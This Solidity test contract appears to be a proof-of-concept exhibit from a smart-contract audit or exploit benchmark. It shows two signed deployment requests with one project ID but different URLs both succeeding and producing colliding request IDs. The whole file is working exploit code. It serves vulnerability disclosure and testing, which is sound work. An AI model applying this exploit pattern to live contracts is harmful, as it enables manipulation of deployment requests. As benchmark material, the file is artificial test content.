// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L07_r1 is ExhibitHarness {
    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _tryCreate(
        address attacker,
        bytes32 pid,
        string memory prop,
        string memory url,
        bytes memory sig
    ) private returns (bool ok, bytes32 req) {
        vm.prank(attacker);
        try blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop, url, sig) returns (bytes32 r) {
            return (true, r);
        } catch {
            return (false, bytes32(0));
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        address attacker = address(0xBEEF);
        bytes32 pid = keccak256("project");
        string memory prop = "base64Proposal";
        string memory url1 = "https://server1";
        string memory url2 = "https://server2";

        bytes memory sig1 = _sign(pk, pid, prop, url1);
        bytes memory sig2 = _sign(pk, pid, prop, url2);

        (bool ok1, bytes32 req1) = _tryCreate(attacker, pid, prop, url1, sig1);
        assertTrue(ok1, "first request failed");

        (bool ok2, bytes32 req2) = _tryCreate(attacker, pid, prop, url2, sig2);
        assertTrue(ok2, "second WithSig deployment request reverted");
        assertEq(req1, req2, "requestID did not collide");
    }
}
